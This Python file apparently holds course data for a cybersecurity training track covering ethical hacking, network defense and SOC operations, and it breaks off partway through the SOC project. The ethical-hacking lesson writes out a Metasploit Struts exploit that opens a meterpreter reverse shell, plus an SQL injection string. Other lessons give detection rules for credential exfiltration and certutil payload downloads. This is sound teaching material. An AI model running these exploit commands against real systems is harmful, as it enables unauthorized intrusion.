"""
cybersecurity.py
Courses for Cybersecurity & Defense Operations track:
1. Ethical Hacking & Penetration Testing (ethical-hacking)
2. Network Security & Packet Defense (network-security)
3. Security Operations Center (SOC) Fundamentals (soc-fundamentals)
4. Digital Forensics & Incident Response (digital-forensics)
"""

import json

def blocks(*items):
    return json.dumps(list(items))

def heading(t): return {"type": "heading", "content": t}
def text(t): return {"type": "text", "content": t}
def code(content, lang="python", output=None): return {"type": "code", "content": content, "language": lang, "output": output}
def tip(t): return {"type": "tip", "content": t}
def warn(t): return {"type": "warning", "content": t}
def lst(*items): return {"type": "list", "content": list(items)}
def example(t): return {"type": "example", "content": t}
def practice(q, a): return {"type": "practice", "content": f"{q}|||{a}"}

COURSES = [
    # ── 1. Ethical Hacking & Penetration Testing ──────────────────────────────
    {
        "slug": "ethical-hacking",
        "title": "Ethical Hacking & Penetration Testing",
        "description": "Master offensive security methodologies: network reconnaissance with Nmap, vulnerability scanning, web exploitation (OWASP Top 10), Metasploit, and professional penetration test reporting.",
        "difficulty": "advanced",
        "duration_weeks": 8,
        "category": "security",
        "skills_gained": ["Reconnaissance & OSINT", "Nmap Port Scanning", "OWASP Top 10 Web Exploits (SQLi, XSS, CSRF)", "Metasploit Framework", "Privilege Escalation", "Remediation Reporting"],
        "prerequisites_text": "Solid comprehension of Linux CLI and TCP/IP networking fundamentals.",
        "modules": [
            {
                "number": 1,
                "title": "Ethical Hacking Methodologies, Reconnaissance & Port Scanning",
                "description": "Understand legal authorization, Rules of Engagement (RoE), passive OSINT reconnaissance, active footprinting, and advanced Nmap port scanning.",
                "hours": 6.5,
                "level": "beginner",
                "lessons": [
                    {
                        "number": 1,
                        "title": "Offensive Security Ethics, OSINT & Nmap Port Scanning",
                        "minutes": 35,
                        "content": blocks(
                            heading("The Ethical Hacking Framework"),
                            text("The line between a criminal cyber hacker and an ethical penetration tester is Authorization. Ethical hackers operate under explicit written legal agreements (Rules of Engagement) to discover and remediate security vulnerabilities before malicious threat actors exploit them."),
                            lst("Phases of Penetration Testing: Reconnaissance -> Scanning -> Gaining Access -> Maintaining Access -> Clearing Tracks / Reporting.",
                                "Passive Reconnaissance (OSINT): Gathering intelligence without interacting directly with target systems (DNS records, WHOIS, certificate transparency logs).",
                                "Active Scanning: Direct interaction probing target ports and services.",
                                "Nmap TCP SYN Stealth Scan (-sS): Sends TCP SYN packets and analyzes responses without completing the 3-way handshake, avoiding connection logging in older firewalls."),
                            code("# Nmap Comprehensive Service & Vulnerability Scan\nnmap -sS -sV -sC -O -T4 -p 1-65535 192.168.1.50 \\\n    -oA nmap_target_audit\n\n# -sS: TCP SYN Stealth Scan\n# -sV: Probe open ports to determine service/version info\n# -sC: Run default Lua vulnerability detection scripts\n# -O: Enable OS detection\n# -oA: Save output in all formats (Normal, XML, Grepable)", "bash", "PORT     STATE SERVICE VERSION\n22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu\n80/tcp   open  http    Apache httpd 2.4.52\n443/tcp  open  ssl/http Apache httpd 2.4.52"),
                            tip("Always obtain signed, written permission with clearly defined target IP ranges and test windows before running active network scans. Scanning without authorization is illegal under computer misuse laws."),
                            warn("Never scan target systems using aggressive timing templates (-T5) on production networks; extreme scan speeds can overwhelm network switches and trigger denial-of-service outages."),
                            example("Financial institutions hire certified Red Teams to conduct simulated adversarial cyberattacks against online banking portals twice annually."),
                            practice("Why is an Nmap TCP SYN scan (-sS) called a 'half-open' scan?", "Because Nmap sends a SYN, waits for a SYN-ACK, and immediately responds with an RST (Reset) to tear down the connection before the 3-way handshake completes.")
                        )
                    }
                ],
                "quiz": [
                    {
                        "question": "What is the critical legal requirement that distinguishes ethical penetration testing from illegal computer hacking?",
                        "options": ["Explicit, written legal authorization and defined Rules of Engagement signed by the system owner", "The operating system used (Linux vs Windows)", "The speed of the network internet connection", "The brand of computer keyboard used"],
                        "correct": 0,
                        "explanation": "Ethical hacking is defined strictly by legal authorization; testing any network or system without explicit prior consent from the owner is illegal."
                    }
                ]
            },
            {
                "number": 2,
                "title": "Web Application Exploitation: OWASP Top 10 Vulnerabilities",
                "description": "Exploit and remediate critical web vulnerabilities: SQL Injection (SQLi), Cross-Site Scripting (XSS), Broken Access Control, CSRF, and Server-Side Request Forgery (SSRF).",
                "hours": 7.5,
                "level": "intermediate",
                "lessons": [
                    {
                        "number": 1,
                        "title": "Exploiting & Remediating SQL Injection (SQLi) & Cross-Site Scripting (XSS)",
                        "minutes": 35,
                        "content": blocks(
                            heading("Web Application Security & OWASP Top 10"),
                            text("The Open Worldwide Application Security Project (OWASP) Top 10 documents the most critical security risks facing web applications. Injection flaws occur when untrusted user input is concatenated directly into command or query interpreters without sanitization."),
                            lst("SQL Injection (SQLi): Untrusted data alters database query logic, allowing attackers to dump tables, bypass authentication, or execute OS commands.",
                                "Cross-Site Scripting (XSS): Malicious JavaScript injected into web pages and executed within victims' browsers (stealing session tokens).",
                                "Stored vs Reflected XSS: Stored XSS persists in a database; Reflected XSS is echoed immediately off a web server in an error message or search query.",
                                "Parameterized Queries: The definitive remediation for SQLi; separates SQL code structure from user data inputs completely."),
                            code("-- Vulnerable SQL query (concatenation):\n-- SELECT * FROM users WHERE user = 'admin' AND pass = '' OR '1'='1';\n\n-- Secure Python Remediation with Parameterized Queries\ncursor.execute(\n    \"SELECT id, email, role FROM users WHERE username = %s AND password_hash = %s\",\n    (input_username, computed_hash)\n)\n# Database treats input strictly as literal string values, neutralizing injection! ", "python", "Parameterized query completely neutralizes all SQL injection payloads"),
                            tip("Enforce a strong Content Security Policy (CSP) HTTP response header to restrict which domains can execute JavaScript, mitigating Cross-Site Scripting impacts."),
                            warn("Never rely on client-side JavaScript validation for security! Attackers bypass browser forms entirely by sending crafted raw HTTP requests via cURL or Burp Suite."),
                            example("The infamous Equifax breach (147 million records compromised) stemmed from an unpatched Apache Struts remote command injection vulnerability."),
                            practice("How do parameterized queries prevent SQL injection?", "Parameterized queries send the SQL command structure to the database engine first to be compiled; user parameters are sent separately as pure data values that can never be executed as code.")
                        )
                    }
                ],
                "quiz": [
                    {
                        "question": "What is the single most effective defense against SQL Injection vulnerabilities in software applications?",
                        "options": ["Using parameterized queries (prepared statements) with database drivers", "Using client-side HTML regex validation", "Using very long passwords", "Hiding the database port number"],
                        "correct": 0,
                        "explanation": "Parameterized queries separate the query structure from the data input, ensuring user inputs are treated strictly as literal data rather than executable SQL syntax."
                    }
                ]
            },
            {
                "number": 3,
                "title": "Exploitation Frameworks, Privilege Escalation & Remediation",
                "description": "Utilize the Metasploit Framework, execute Linux/Windows privilege escalation techniques, understand post-exploitation, and write professional executive remediation reports.",
                "hours": 7.5,
                "level": "advanced",
                "lessons": [
                    {
                        "number": 1,
                        "title": "Metasploit Exploitation, Meterpreter Sessions & Privilege Escalation",
                        "minutes": 35,
                        "content": blocks(
                            heading("Exploitation Frameworks & Privilege Escalation"),
                            text("Once a vulnerability is identified, penetration testers utilize exploitation frameworks to demonstrate real-world impact. Gaining initial unprivileged access is step one; privilege escalation leverages misconfigured SUID binaries, kernel vulnerabilities, or sudo privileges to escalate from a standard user to root / SYSTEM."),
                            lst("Metasploit Framework (MSF): Modular penetration testing suite containing thousands of verified exploits, payloads, and post-exploitation modules.",
                                "Meterpreter: Advanced in-memory staged payload that operates purely in RAM without writing executable binaries to disk, evading standard antivirus.",
                                "Linux Privilege Escalation: Exploiting misconfigured SUID binaries (chmod u+s), cron jobs, or sudo permissions (sudo -l).",
                                "Executive Reporting: Translating technical vulnerabilities into business risks with Common Vulnerability Scoring System (CVSS v3) ratings and clear remediation guidance."),
                            code("# Metasploit Framework Console Session\nmsfconsole -q\nuse exploit/multi/http/apache_struts_action\nset RHOSTS 192.168.1.50\nset LHOST 192.168.1.10\nset PAYLOAD linux/x64/meterpreter/reverse_tcp\nexploit\n\n# Meterpreter session established:\nmeterpreter > sysinfo\nmeterpreter > getuid  # Server: www-data\nmeterpreter > shell\n$ sudo -l  # Check for privilege escalation misconfigurations", "bash", "Meterpreter session 1 opened (192.168.1.10:4444 -> 192.168.1.50:49210)"),
                            tip("A penetration test is only as valuable as its final report. Structure findings with: Severity (CVSS), Executive Summary, Technical Reproduction Steps, and Prioritized Remediation Recommendations."),
                            warn("Never alter files or leave backdoors on client target systems! Always keep detailed logs of every command executed and clean up all test files before concluding engagement."),
                            example("CrowdStrike and Mandiant Red Teams conduct simulated adversary simulations testing whether enterprise SOC analysts detect lateral movement before sensitive data is accessed."),
                            practice("What is an SUID bit in Linux and how can it lead to privilege escalation?", "The SUID (Set User ID) bit allows a binary to execute with the permissions of the file owner (often root); if a SUID binary has security flaws or permits command execution, unprivileged users can elevate to root.")
                        )
                    }
                ],
                "quiz": [
                    {
                        "question": "Why is the Meterpreter payload widely utilized in professional penetration testing?",
                        "options": ["It resides purely in memory (RAM) and injects into existing system processes, minimizing disk footprints and evading basic file-based antivirus scanners", "It speeds up network Wi-Fi connections", "It automatically fixes code bugs", "It deletes all system log files in 1 millisecond"],
                        "correct": 0,
                        "explanation": "Meterpreter is an advanced in-memory payload that runs reflectively inside existing processes without touching the disk, providing robust post-exploitation capabilities."
                    }
                ]
            }
        ],
        "project": {
            "title": "Comprehensive Web Application Penetration Test & Audit Report",
            "description": "Perform an authorized simulated penetration test against a deliberately vulnerable target environment: execute network reconnaissance with Nmap, identify OWASP Top 10 vulnerabilities (SQLi and XSS), exploit a vulnerable service to gain a shell, document privilege escalation vectors, and author a professional executive remediation report.",
            "objective": "Demonstrate professional offensive security assessment and technical reporting capabilities.",
            "requirements": ["Documented Nmap service and version reconnaissance logs", "Successful exploitation of web vulnerability with proof-of-concept", "Privilege escalation audit demonstrating remediation gaps", "Executive-ready Penetration Test Report with CVSS scoring"],
            "steps": ["Scan target subnet and identify exposed ports and service versions", "Perform manual and automated web vulnerability assessments", "Document exploitation proof-of-concept with screenshots", "Write final executive summary and technical remediation roadmap"],
            "expected_output": "An industry-standard penetration test report detailing identified CVE vulnerabilities, impact analyses, CVSS ratings, and actionable code fixes.",
            "difficulty": "advanced"
        }
    },

    # ── 2. Network Security & Packet Defense ──────────────────────────────────
    {
        "slug": "network-security",
        "title": "Network Security & Packet Defense",
        "description": "Analyze network traffic at the packet level with Wireshark, configure stateful firewalls, deploy Snort Intrusion Detection Systems (IDS/IPS), inspect TLS handshakes, and establish secure VPN tunnels.",
        "difficulty": "intermediate",
        "duration_weeks": 8,
        "category": "security",
        "skills_gained": ["Wireshark Packet Analysis", "TCP/IP Protocol Inspection", "Stateful Firewall Rule Design (iptables/nftables)", "Intrusion Detection Systems (Snort / Suricata)", "TLS 1.3 Cryptographic Handshakes", "Virtual Private Networks (IPsec / WireGuard)"],
        "prerequisites_text": "Foundational understanding of TCP/IP networking (IP addressing, subnets, ports).",
        "modules": [
            {
                "number": 1,
                "title": "Packet Analysis, TCP/IP Internals & Wireshark",
                "description": "Deconstruct network protocols at the byte level: Ethernet frames, IP headers, TCP 3-way handshakes, UDP, DNS lookups, and Wireshark capture filters.",
                "hours": 6.5,
                "level": "beginner",
                "lessons": [
                    {
                        "number": 1,
                        "title": "Wireshark Packet Analysis, TCP 3-Way Handshakes & DNS Dissection",
                        "minutes": 35,
                        "content": blocks(
                            heading("Deep Packet Inspection with Wireshark"),
                            text("Everything on the internet travels as binary packets across physical and wireless media. Network security analysts inspect packets directly to diagnose network latency, identify unencrypted credentials, and detect malicious lateral movement."),
                            lst("OSI Model Layers: Layer 2 Data Link (Ethernet frames), Layer 3 Network (IP packets), Layer 4 Transport (TCP segments, UDP datagrams), Layer 7 Application (HTTP, DNS, SSH).",
                                "TCP 3-Way Handshake: SYN (Synchronize sequence number) -> SYN-ACK (Acknowledge and synchronize) -> ACK (Connection established).",
                                "Capture Filters vs Display Filters: Capture filters (BPF syntax: host 192.168.1.1 and port 80) discard packets before saving to disk; Display filters (ip.addr == 10.0.0.1 && tcp.port == 443) filter displayed packets in Wireshark.",
                                "TCP RST (Reset) Flag: Abruptly terminates an invalid or unauthorized TCP connection."),
                            code("# Wireshark Display Filter Syntax\n# 1. Isolate cleartext HTTP POST credentials:\nhttp.request.method == \"POST\" && (http contains \"password\" || http contains \"token\")\n\n# 2. Detect suspicious DNS tunneling exfiltration:\ndns.flags.response == 0 && frame.len > 150\n\n# 3. Detect TCP SYN flood port scan attempt:\ntcp.flags.syn == 1 && tcp.flags.ack == 0", "wireshark", "Filtered 1,200,000 packets down to 4 anomalous exfiltration packets in 0.2s"),
                            tip("Use Wireshark's 'Follow TCP Stream' feature to reassemble fragmented TCP segments into a clean, human-readable bidirectional conversation transcript."),
                            warn("Never transmit passwords or API keys over unencrypted protocols (HTTP, Telnet, FTP). Anyone on the same local Wi-Fi or network switch can capture credentials in plaintext!"),
                            example("Incident response teams analyze packet captures (.pcap files) from firewall taps to reconstruct the exact data exfiltrated during ransomware breaches."),
                            practice("What occurs during a TCP 3-way handshake if the destination port is closed on the target server?", "The target operating system responds with a TCP RST-ACK packet, immediately informing the client that the port is closed and refusing connection.")
                        )
                    }
                ],
                "quiz": [
                    {
                        "question": "What is the correct flag sequence in a standard successful TCP 3-way handshake?",
                        "options": ["SYN -> SYN-ACK -> ACK", "ACK -> FIN -> RST", "HELLO -> OK -> CONNECT", "PING -> PONG -> DATA"],
                        "correct": 0,
                        "explanation": "The client initiates with SYN, the server acknowledges and synchronizes with SYN-ACK, and the client completes the handshake with ACK."
                    }
                ]
            },
            {
                "number": 2,
                "title": "Stateful Firewalls, Packet Filtering & nftables",
                "description": "Configure stateful packet filters with Linux iptables/nftables, manage network zones, implement connection tracking (conntrack), and defend against DoS attacks.",
                "hours": 7.0,
                "level": "intermediate",
                "lessons": [
                    {
                        "number": 1,
                        "title": "Stateful Packet Inspection (SPI), Connection Tracking & nftables Rules",
                        "minutes": 35,
                        "content": blocks(
                            heading("Stateful Packet Filtering"),
                            text("A stateless firewall inspects every packet in isolation based solely on IP addresses and ports. A Stateful Packet Inspection (SPI) firewall maintains an in-memory Connection Tracking table (conntrack), verifying that incoming packets correspond to legitimate, established outbound connections initiated by internal hosts."),
                            lst("Connection States: NEW (initiating packet), ESTABLISHED (packet belongs to an ongoing session), RELATED (packet initiates a secondary related connection, e.g., FTP data), INVALID (corrupted or malformed packet).",
                                "Default Deny Policy: Security best practice where all traffic is blocked by default; only explicitly permitted ports and IPs are whitelisted.",
                                "nftables: The modern, high-performance successor to iptables in the Linux kernel, offering atomic rule updates and faster evaluation."),
                            code("#!/usr/sbin/nft -f\n# Production nftables Firewall Configuration\nflush ruleset\n\ntable inet filter {\n    chain input {\n        type filter hook input priority 0; policy drop; # Default Deny!\n        \n        # Allow loopback traffic\n        iif \"lo\" accept\n        \n        # Allow established and related traffic (stateful SPI guarantee)\n        ct state { established, related } accept\n        ct state invalid drop\n        \n        # Allow public HTTPS and SSH with rate-limiting\n        tcp dport 443 accept\n        tcp dport 22 meter ssh-meter { ip saddr limit rate 5/minute } accept\n    }\n}", "nftables", "Firewall blocks all unsolicited inbound packets while permitting legitimate return traffic"),
                            tip("Always configure a rate-limiting meter on SSH (port 22) rules in your firewall to neutralize brute-force password-guessing bots automatically."),
                            warn("Be cautious when modifying remote firewall rules over SSH! If you drop the INPUT policy before allowing port 22 or ESTABLISHED traffic, you will lock yourself out of the server permanently!"),
                            example("Cloud providers (AWS Security Groups, Cloudflare) run stateful firewall engines processing billions of packet evaluations per second at network line-rate."),
                            practice("What is the primary vulnerability of a stateless firewall compared to a stateful firewall?", "A stateless firewall cannot determine whether an incoming packet is a response to an internal request; attackers can forge packets with SYN-ACK flags to bypass simple stateless port rules.")
                        )
                    }
                ],
                "quiz": [
                    {
                        "question": "What is the security significance of the 'ct state { established, related } accept' rule in a stateful Linux firewall?",
                        "options": ["It automatically permits incoming reply packets belonging to connections that were initiated from inside the trusted network", "It turns off the firewall to save CPU power", "It allows anyone on the internet to log in as root", "It reformats the hard drive"],
                        "correct": 0,
                        "explanation": "Connection tracking verifies that incoming packets belong to established outbound sessions, permitting legitimate responses while dropping unsolicited inbound attack traffic."
                    }
                ]
            },
            {
                "number": 3,
                "title": "Intrusion Detection Systems (Snort) & Encrypted VPN Tunnels",
                "description": "Deploy signature and anomaly-based IDS with Snort, write custom detection rules, inspect TLS 1.3 cryptographic handshakes, and configure WireGuard VPN tunnels.",
                "hours": 7.5,
                "level": "advanced",
                "lessons": [
                    {
                        "number": 1,
                        "title": "Snort IDS Rule Writing, TLS 1.3 Handshakes & WireGuard VPNs",
                        "minutes": 35,
                        "content": blocks(
                            heading("Intrusion Detection Systems & Cryptographic Privacy"),
                            text("Firewalls permit or deny traffic based on IP headers and ports; they cannot detect an SQL injection attack arriving over legitimate port 443. Intrusion Detection Systems (IDS/IPS) inspect packet payloads against signatures and behavioral anomalies to trigger alerts or drop malicious connections in real-time."),
                            lst("Snort / Suricata: Open-source packet-sniffing IDS/IPS engines that evaluate traffic against rule files.",
                                "Signature Rule Syntax: action proto src_ip src_port -> dst_ip dst_port (options).",
                                "TLS 1.3 Handshake: Perfect Forward Secrecy (PFS), zero cleartext certificate exchange, and reduced latency (1-RTT handshake).",
                                "WireGuard: Modern, state-of-the-art VPN protocol replacing legacy IPsec/OpenVPN with modern cryptography (Noise protocol, ChaCha20, Curve25519) in under 4,000 lines of code."),
                            code("# Snort IDS Custom Signature: Detect Outbound Credit Card Exfiltration\nalert tcp $HOME_NET any -> $EXTERNAL_NET any (\n    msg:\"SECURITY ALERT: Potential Plaintext Credit Card Exfiltration\";\n    pcre:\"/4[0-9]{12}(?:[0-9]{3})?/\"; # Visa credit card regex pattern\n    sid:1000001;\n    rev:1;\n)\n\n# WireGuard VPN Interface Config (/etc/wireguard/wg0.conf)\n[Interface]\nPrivateKey = aAAA...=\nAddress = 10.0.0.1/24\nListenPort = 51820\n[Peer]\nPublicKey = bBBB...=\nAllowedIPs = 10.0.0.2/32", "bash", "Snort flags anomalous credit card string; WireGuard encrypts all tunnel traffic with ChaCha20"),
                            tip("Deploy IDS sensors in span/mirror ports for passive intrusion detection (IDS), or inline between switches for active intrusion prevention (IPS) that can drop attack packets."),
                            warn("Remember that an IDS cannot inspect encrypted payload data (HTTPS/TLS) without SSL/TLS decryption offloading or endpoint-based visibility agents."),
                            example("Corporate enterprises enforce always-on WireGuard VPN tunnels on remote laptops to ensure all employee traffic routes through corporate security inspection stacks."),
                            practice("What is Perfect Forward Secrecy (PFS) in TLS cryptography?", "PFS generates unique ephemeral session keys (via Diffie-Hellman) for each connection; even if the server's master private key is stolen in the future, past recorded encrypted sessions cannot be decrypted.")
                        )
                    }
                ],
                "quiz": [
                    {
                        "question": "Why is an Intrusion Detection System (IDS) like Snort needed even when an enterprise has a stateful firewall?",
                        "options": ["A firewall only inspects IP headers and ports; an IDS inspects the actual packet payload content for attack signatures like SQL injection or exploit shellcode", "An IDS replaces computer RAM", "An IDS speeds up download speeds", "Firewalls cannot connect to routers"],
                        "correct": 0,
                        "explanation": "Firewalls evaluate traffic boundaries (IP/port level); an IDS examines deep packet payload content to detect exploits hiding inside legitimate allowed ports like 80 or 443."
                    }
                ]
            }
        ],
        "project": {
            "title": "Enterprise Network Defense & Packet Inspection Sensor",
            "description": "Build an end-to-end network defense system: capture and analyze a simulated network attack .pcap file in Wireshark, author custom Snort IDS detection rules that flag malicious exploit signatures, deploy a stateful nftables firewall with a default-deny policy, and establish an encrypted WireGuard VPN tunnel.",
            "objective": "Demonstrate professional packet analysis, intrusion detection, and network perimeter defense.",
            "requirements": ["Wireshark packet capture analysis isolating malicious C2 traffic", "Custom Snort rule file triggering alerts on exploit patterns", "Hardened stateful nftables firewall script", "Functional encrypted WireGuard VPN tunnel configuration"],
            "steps": ["Analyze network trace file and extract attacker IP, user agent, and payload", "Write and test custom Snort rule catching the attack pattern", "Deploy stateful nftables rules with connection tracking and rate limiting", "Configure WireGuard peer keys and test encrypted packet transmission"],
            "expected_output": "A fully documented network defense portfolio detailing identified packet anomalies, verified Snort alerts, and hardened firewall architectures.",
            "difficulty": "advanced"
        }
    },

    # ── 3. Security Operations Center (SOC) Fundamentals ──────────────────────
    {
        "slug": "soc-fundamentals",
        "title": "Security Operations Center (SOC) Fundamentals",
        "description": "Master blue team defense operations: Security Information and Event Management (SIEM), Splunk search processing language (SPL), alert triage, incident response lifecycles, and threat hunting with the MITRE ATT&CK framework.",
        "difficulty": "intermediate",
        "duration_weeks": 8,
        "category": "security",
        "skills_gained": ["SIEM Platforms (Splunk / Elastic)", "Splunk Search Processing Language (SPL)", "SOC Tier-1 Alert Triage", "MITRE ATT&CK Framework Mapping", "Incident Response Lifecycle (NIST SP 800-61)", "Threat Hunting & Log Correlation"],
        "prerequisites_text": "Basic knowledge of operating systems, event logs, and networking.",
        "modules": [
            {
                "number": 1,
                "title": "SOC Roles, The Incident Response Lifecycle & MITRE ATT&CK",
                "description": "Understand SOC Tier 1/2/3 responsibilities, the NIST SP 800-61 Incident Response Lifecycle, and threat actor behavior mapping with MITRE ATT&CK.",
                "hours": 6.5,
                "level": "beginner",
                "lessons": [
                    {
                        "number": 1,
                        "title": "SOC Operations, NIST Incident Handling & MITRE ATT&CK Matrices",
                        "minutes": 35,
                        "content": blocks(
                            heading("The Frontlines of Cyber Defense: The SOC"),
                            text("A Security Operations Center (SOC) is a centralized team responsible for monitoring, detecting, analyzing, and responding to cybersecurity incidents 24/7/365. Analysts work in structured tiers to triage thousands of daily security alerts generated by firewalls, endpoints, and identity providers."),
                            lst("SOC Tier 1 (Triage Analyst): Monitors SIEM alert queues, triages initial alarms, filters false positives, escalates real incidents.",
                                "SOC Tier 2 (Incident Responder): Deep dive investigation, infected host containment, forensic root-cause analysis, remediation.",
                                "SOC Tier 3 (Threat Hunter): Proactively hunts for stealthy adversaries lurking in networks without waiting for alerts.",
                                "NIST SP 800-61 Lifecycle: 1. Preparation -> 2. Detection & Analysis -> 3. Containment, Eradication & Recovery -> 4. Post-Incident Activity (Lessons Learned).",
                                "MITRE ATT&CK: Globally accessible knowledge base of adversary tactics (Goals, e.g., Persistence) and techniques (Actions, e.g., Registry Run Keys)."),
                            code("# Incident Triage Ticket Structure\n[ALERT ID: SEC-84920]\nTimestamp: 2025-03-15T04:21:18Z\nSeverity: HIGH (CVSS 8.2)\nHost: WKS-FINANCE-042 (10.0.4.15)\nUser: accounting_dept_mgr\nAlert: Suspicious PowerShell Process Spawned by Word Document\nMITRE Technique: T1059.001 (PowerShell Execution), T1566.001 (Spearphishing Attachment)\nTriage Finding: True Positive -> Host quarantined from network at 04:24Z", "text", "Tier 1 analyst isolated host within 3 minutes of initial trigger"),
                            tip("When triaging alerts, always verify the 'Pyramid of Pain': Hash values and IP addresses are trivial for attackers to change; behavioral Tactics, Techniques, and Procedures (TTPs) are painful and expensive for attackers to modify."),
                            warn("Never execute suspected malware on your physical corporate workstation! Analyze suspicious files strictly inside isolated, non-networked malware sandboxes (Cuckoo Sandbox / Any.run)."),
                            example("Target and Equifax revamped their entire cybersecurity programs around 24/7 SOC Tier-1 through Tier-3 escalation protocols following high-profile data breaches."),
                            practice("What are the four phases of the NIST SP 800-61 Incident Handling process?", "1. Preparation, 2. Detection & Analysis, 3. Containment, Eradication & Recovery, 4. Post-Incident Activity (Lessons Learned).")
                        )
                    }
                ],
                "quiz": [
                    {
                        "question": "What is the primary role of a Tier-1 SOC Security Analyst?",
                        "options": ["Monitoring SIEM dashboards, triaging security alerts, filtering false positives, and escalating genuine incidents to Tier-2", "Writing operating systems from scratch", "Installing physical Ethernet cables in data centers", "Selling software licenses to customers"],
                        "correct": 0,
                        "explanation": "Tier-1 analysts are the first line of defense, monitoring incoming alert queues, performing initial triage, and escalating validated incidents to senior responders."
                    }
                ]
            },
            {
                "number": 2,
                "title": "SIEM Fundamentals, Log Ingestion & Splunk SPL Querying",
                "description": "Master Security Information and Event Management (SIEM): log normalization, Windows Event Logs (Sysmon), forwarders, and writing Splunk Search Processing Language (SPL).",
                "hours": 7.5,
                "level": "intermediate",
                "lessons": [
                    {
                        "number": 1,
                        "title": "Log Aggregation, Windows Sysmon & Splunk Search Processing Language",
                        "minutes": 35,
                        "content": blocks(
                            heading("The Brain of the SOC: The SIEM"),
                            text("A single enterprise generates billions of event log lines daily across servers, active directory domain controllers, firewalls, and cloud services. A Security Information and Event Management (SIEM) system ingests, normalizes, indexes, and correlates these disparate logs in real-time, firing alerts when anomalous patterns emerge."),
                            lst("Windows Security Event IDs: Event 4624 (Successful Logon), Event 4625 (Failed Logon), Event 4672 (Admin Privileges Assigned).",
                                "Sysmon (System Monitor): Deep Windows endpoint telemetry: Event 1 (Process Creation with full command-line arguments), Event 3 (Network Connection), Event 7 (Image Loaded).",
                                "Splunk SPL (Search Processing Language): Pipeline-based querying language (search | filter | stats | evaluate)."),
                            code("# Splunk SPL: Detect Brute-Force Password Guessing Followed by Success\nindex=windows_security (EventCode=4625 OR EventCode=4624)\n| eval action=if(EventCode==4625, \"Failure\", \"Success\")\n| stats count(eval(action==\"Failure\")) as fail_count, count(eval(action==\"Success\")) as success_count by src_ip, user\n| where fail_count > 10 AND success_count >= 1\n| sort - fail_count", "splunk", "Isolates IP 192.168.1.100: 45 failed logins followed by 1 successful login on user 'administrator'!"),
                            tip("Always log process command lines! Threat actors disguise malicious binaries by renaming them (e.g., renaming mimikatz.exe to svchost.exe), but process telemetry reveals anomalous command flags."),
                            warn("Be aware of alert fatigue! If a SIEM rule generates 500 alerts a day with 99% false positives, analysts will begin ignoring the alert, allowing genuine intrusions to slip past unnoticed. Continuously tune detection thresholds."),
                            example("Financial trading firms aggregate terabytes of authentication and trading logs daily into Splunk and Elastic clusters to detect insider trading and external credential stuffing."),
                            practice("What does Windows Event Code 4625 indicate in an Active Directory log?", "Event Code 4625 records a failed account logon attempt, documenting the target username, source IP address, and failure reason code.")
                        )
                    }
                ],
                "quiz": [
                    {
                        "question": "In Windows Event Log auditing, which Event Code specifically records a failed account logon attempt?",
                        "options": ["Event Code 4625", "Event Code 4624", "Event Code 100", "Event Code 0001"],
                        "correct": 0,
                        "explanation": "Windows Security Event Code 4625 documents an account logon failure, including the workstation name, user identity, and logon type."
                    }
                ]
            },
            {
                "number": 3,
                "title": "Threat Hunting, Correlation Rules & Automated SOAR Playbooks",
                "description": "Construct SIEM correlation rules, execute proactive threat hunts using the MITRE ATT&CK matrix, and automate incident response with SOAR playbooks.",
                "hours": 7.5,
                "level": "advanced",
                "lessons": [
                    {
                        "number": 1,
                        "title": "Proactive Threat Hunting, SIEM Correlation Rules & SOAR Playbooks",
                        "minutes": 35,
                        "content": blocks(
                            heading("From Reactive Alerting to Proactive Threat Hunting"),
                            text("Sophisticated nation-state advanced persistent threats (APTs) live in corporate networks for an average of 200+ days ('dwell time') without tripping standard antivirus alerts. Threat hunting is a proactive, hypothesis-driven defense technique where analysts search for indicators of compromise (IoCs) and behavioral anomalies before alerts fire."),
                            lst("Hypothesis-Driven Hunting: Formulate a hypothesis based on threat intelligence (e.g., 'An adversary is using Living-off-the-Land Binaries like certutil to download payloads').",
                                "Living off the Land (LotL): Adversaries using legitimate, pre-installed Windows administration tools (PowerShell, WMI, Bitsadmin) to blend into baseline system traffic.",
                                "SOAR (Security Orchestration, Automation, and Response): Automated playbooks that isolate infected hosts via EDR, block IPs on firewalls, and disable compromised user accounts in seconds without human delay."),
                            code("# Splunk SPL Threat Hunt: Detect Living-off-the-Land certutil.exe download\nindex=sysmon EventCode=1 (Image=\"*\\\\certutil.exe\" OR OriginalFileName=\"CertUtil.exe\")\n| where match(CommandLine, \"(?i)(-urlcache|-split|http)\")\n| table _time, host, user, ParentImage, CommandLine\n# Legitimate admins rarely download files from external URLs using certutil! ", "splunk", "Flagged compromised host where certutil.exe downloaded payload from external pastebin URL"),
                            tip("Base threat hunting hypotheses on MITRE ATT&CK techniques: focus on Discovery (T1087 Account Discovery) and Lateral Movement (T1021 Remote Services)."),
                            warn("Never automate host isolation in SOAR playbooks without strict validation checks on critical infrastructure (like Domain Controllers or ERP databases)! Mistakenly isolating an active core server can halt corporate operations."),
                            example("Mandiant and CrowdStrike threat hunting specialists proactively sweep client enterprise networks for anomalous LOLBins and beaconing traffic."),
                            practice("What is a 'Living-off-the-Land' (LotL) attack technique?", "A technique where attackers use legitimate, built-in operating system binaries (like PowerShell, certutil, or WMI) to execute malicious actions without dropping foreign malware onto disk.")
                        )
                    }
                ],
                "quiz": [
                    {
                        "question": "What is the primary objective of automated Security Orchestration, Automation, and Response (SOAR) playbooks?",
                        "options": ["To execute automated response actions (like isolating hosts or disabling compromised accounts) in seconds to contain incidents without human delay", "To turn off the building's lights", "To replace all human employees with printers", "To delete the internet connection"],
                        "correct": 0,
                        "explanation": "SOAR automates repetitive response workflows, accelerating Mean Time to Respond (MTTR) by containing infected machines and blocking threats instantaneously."
                    }
                ]
            }
        ],
        "project": {
            "title": "SOC Incident Triage & Threat Hunting Investigation Dossier",
            "description": "Conduct a realistic Security Operations Center investigation: ingest multi-source event logs (Windows Security, Sysmon, Firewall) into a SIEM, write Splunk SPL queries to triage an active brute-force intrusion, trace lateral movement using the MITRE ATT&CK framework, and author a comprehensive Incident Response Ticket and containment playbook.",
            "objective": "Demonstrate professional SOC Tier-1/Tier-2 alert triage and forensic log correlation capabilities.",
            "requirements": ["Multi-source log ingestion dataset with Windows Event Logs and Sysmon", "Splunk SPL queries isolating unauthorized logons and command execution", "MITRE ATT&CK technique mapping table", "Formal SOC Incident Response Ticket with containment steps"],
            "steps": ["Analyze raw event logs and identify initial access timestamp", "Write Splunk SPL queries correlating failed logons with privileged execution", "Trace attacker command-line execution and map to MITRE ATT&CK IDs", "Draft professional incident remediation and containment report"],
